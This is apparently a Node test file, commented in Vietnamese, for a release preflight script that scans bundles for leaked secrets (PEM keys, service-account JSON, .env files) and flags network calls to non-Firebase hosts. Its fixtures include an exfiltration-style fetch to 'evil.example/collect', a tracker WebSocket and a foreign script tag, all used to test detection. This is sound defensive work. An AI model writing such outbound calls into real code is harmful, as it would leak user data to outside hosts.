// Test các hàm kiểm của scripts/release/preflight.mjs (M5-DEPLOY).
// Chạy: node --test scripts/release/preflight.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { findExternalReferences, isAllowedExternalHost, isSecretFileName, scanTextForSecrets } from './preflight.mjs';

test('phát hiện khoá bí mật trong bundle và bỏ qua nội dung thường', () => {
  assert.ok(scanTextForSecrets('const x = "-----BEGIN PRIVATE KEY-----\\nMIIE";').some(hit => hit.name.includes('PEM')));
  assert.ok(scanTextForSecrets('{"type":"service_account","private_key":"abc"}').some(hit => hit.name.includes('service account')));
  assert.ok(scanTextForSecrets('SMTF_CRON_SECRET=abcdef123456').some(hit => hit.name.includes('SMTF_CRON_SECRET')));
  assert.deepEqual(scanTextForSecrets('const apiKey = "public-firebase-key"; fetch("/api/health");'), []);
  assert.equal(isSecretFileName('.env'), true);
  assert.equal(isSecretFileName('.env.example'), false);
  assert.equal(isSecretFileName('outputs/hcmc-poc/asset-loader-32.js'), false);
  assert.equal(isSecretFileName('serviceAccountKey.json'), true);
});

test('chỉ cho phép domain Firebase, chặn domain lạ', () => {
  for (const host of [
    'demo-smtf.firebaseapp.com',
    'demo-smtf-default-rtdb.firebaseio.com',
    'demo-smtf-default-rtdb.asia-southeast1.firebasedatabase.app',
    'firestore.googleapis.com',
    'identitytoolkit.googleapis.com',
    'securetoken.googleapis.com',
  ]) assert.equal(isAllowedExternalHost(host), true, host);
  for (const host of ['evil.example', 'firebaseio.com.evil.example', 'storage.googleapis.com', 'cdn.jsdelivr.net']) {
    assert.equal(isAllowedExternalHost(host), false, host);
  }
});

test('bắt network tới domain ngoài trong HTML/CSS/JS, bỏ qua đường dẫn tương đối và Firebase', () => {
  const evil = findExternalReferences({ relPath: 'hcmc-poc/app.js', text: 'fetch("https://evil.example/collect?x=1")' });
  assert.equal(evil.length, 1);
  assert.equal(evil[0].host, 'evil.example');

  const wsEvil = findExternalReferences({ relPath: 'assets/app.js', text: 'new WebSocket("wss://tracker.example/ws")' });
  assert.equal(wsEvil.length, 1);

  const htmlEvil = findExternalReferences({ relPath: 'index.html', text: '<script src="https://cdn.example.com/x.js"></script>' });
  assert.equal(htmlEvil.length, 1);

  const allowed = findExternalReferences({
    relPath: 'assets/app.js',
    text: 'fetch("https://firestore.googleapis.com/v1/projects/x"); const rtdb = "wss://demo-default-rtdb.firebaseio.com";',
  });
  assert.deepEqual(allowed, []);

  const relative = findExternalReferences({
    relPath: 'hcmc-poc/app.js',
    text: 'fetch("./data/bac/manifest.json"); fetch("/hcmc-poc/data/facades-30.json?v=31a");',
  });
  assert.deepEqual(relative, []);
});
